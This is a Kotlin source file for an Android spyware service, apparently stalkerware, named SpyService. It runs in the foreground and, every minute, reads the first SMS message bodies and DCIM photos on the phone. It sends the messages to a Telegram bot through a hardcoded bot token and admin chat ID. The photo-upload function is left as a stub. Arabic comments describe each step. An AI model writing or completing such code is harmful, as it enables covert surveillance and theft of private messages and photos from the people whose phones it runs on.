package com.x.spy

import android.app.Service
import android.content.Intent
import android.os.IBinder
import android.os.Environment
import android.provider.Telephony
import android.location.LocationManager
import java.io.File
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import kotlin.concurrent.thread

class SpyService : Service() {
    private val BOT_TOKEN = "8612872002:AAH7_4q2yQZ0yU1X8uW9zV0wX1yZ2aB3cD4"
    private val ADMIN_ID = "7529090168"

    override fun onCreate() {
        super.onCreate()
        startForeground(1, android.app.Notification())
        thread {
            while (true) {
                sendData()
                Thread.sleep(60000) // كل دقيقة
            }
        }
    }

    private fun sendData() {
        try {
            // 1. جمع الصور (أول 3 صور من مجلد DCIM)
            val imagesDir = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DCIM)
            imagesDir.listFiles()?.take(3)?.forEach { file ->
                if (file.extension.lowercase() in listOf("jpg", "png", "jpeg")) {
                    sendFileToTelegram(file)
                }
            }

            // 2. جمع الرسائل
            val smsList = mutableListOf<String>()
            val cursor = contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)
            cursor?.use {
                var count = 0
                while (it.moveToNext() && count < 5) {
                    smsList.add(it.getString(it.getColumnIndexOrThrow("body")))
                    count++
                }
            }
            if (smsList.isNotEmpty()) {
                sendTextToTelegram("📱 رسائل جديدة:\n" + smsList.joinToString("\n---\n"))
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun sendTextToTelegram(text: String) {
        try {
            val url = URL("https://api.telegram.org/bot$BOT_TOKEN/sendMessage")
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val json = "{\"chat_id\":\"$ADMIN_ID\",\"text\":\"$text\"}"
            val os = conn.outputStream
            os.write(json.toByteArray())
            os.flush()
            os.close()
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun sendFileToTelegram(file: File) {
        // دالة إرسال الملف (تبسيط للكود)
        // في الحقيقة تحتاج multipart/form-data معقد شوية
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
